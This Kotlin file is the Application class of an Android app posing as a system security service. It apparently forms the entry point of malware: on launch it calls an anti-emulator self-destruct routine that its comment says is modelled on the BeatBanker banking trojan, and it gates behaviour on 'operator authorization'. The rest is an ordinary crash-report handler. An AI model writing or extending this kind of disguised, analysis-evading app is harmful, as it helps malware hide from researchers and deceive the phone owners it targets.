package com.android.security.services

import android.app.Application
import android.os.Build
import android.util.Log
import com.android.security.services.crypto.IntegrityCheck
import com.android.security.services.crypto.DeviceAuth
import com.android.security.services.opsec.AntiVm
import java.io.File
import java.io.PrintWriter
import java.io.StringWriter

class SecurityApp : Application() {
    companion object {
        private const val TAG = "SecSvc"
        const val CRASH_DIR = "crash_reports"
    }

    override fun onCreate() {
        super.onCreate()

        // BeatBanker-style self-destruct: kill process if emulator detected
        AntiVm.checkAndSelfDestruct(this, 0.8f)

        // APK signature integrity check
        val integrityOk = IntegrityCheck.verify(this)
        if (!integrityOk) {
            Log.w(TAG, "Integrity check FAILED — running in degraded mode")
        }

        // Device authorization
        if (!DeviceAuth.isAuthorized(this)) {
            Log.i(TAG, "Device not yet authorized. Waiting for operator authorization.")
        }

        val previousHandler = Thread.getDefaultUncaughtExceptionHandler()

        Thread.setDefaultUncaughtExceptionHandler { thread, ex ->
            Log.e(TAG, "=== UNCAUGHT EXCEPTION ===")
            Log.e(TAG, "Thread: ${thread.name}")
            Log.e(TAG, "Exception: ${ex.javaClass.name}: ${ex.message}")
            Log.e(TAG, android.util.Log.getStackTraceString(ex))
            saveCrashReport(thread, ex)
            previousHandler?.uncaughtException(thread, ex)
        }
    }

    private fun saveCrashReport(thread: Thread, ex: Throwable) {
        try {
            val dir = File(filesDir, CRASH_DIR)
            dir.mkdirs()
            val sw = StringWriter()
            sw.write("=== CRASH REPORT ===\n")
            sw.write("Time: ${System.currentTimeMillis()}\n")
            sw.write("Device: ${Build.MODEL} (${Build.MANUFACTURER})\n")
            sw.write("Android: ${Build.VERSION.RELEASE} (SDK ${Build.VERSION.SDK_INT})\n")
            sw.write("Thread: ${thread.name}\n")
            sw.write("Exception: ${ex.javaClass.name}: ${ex.message}\n")
            sw.write("Stack trace:\n")
            val pw = PrintWriter(sw)
            ex.printStackTrace(pw)
            pw.flush()
            sw.write("\nCause:\n")
            var cause = ex.cause
            while (cause != null) {
                sw.write("Caused by: ${cause.javaClass.name}: ${cause.message}\n")
                cause = cause.cause
            }
            val f = File(dir, "crash_${System.currentTimeMillis()}.txt")
            f.writeText(sw.toString())
            Log.e(TAG, "Crash saved to ${f.absolutePath}")
        } catch (_: Exception) {}
    }
}
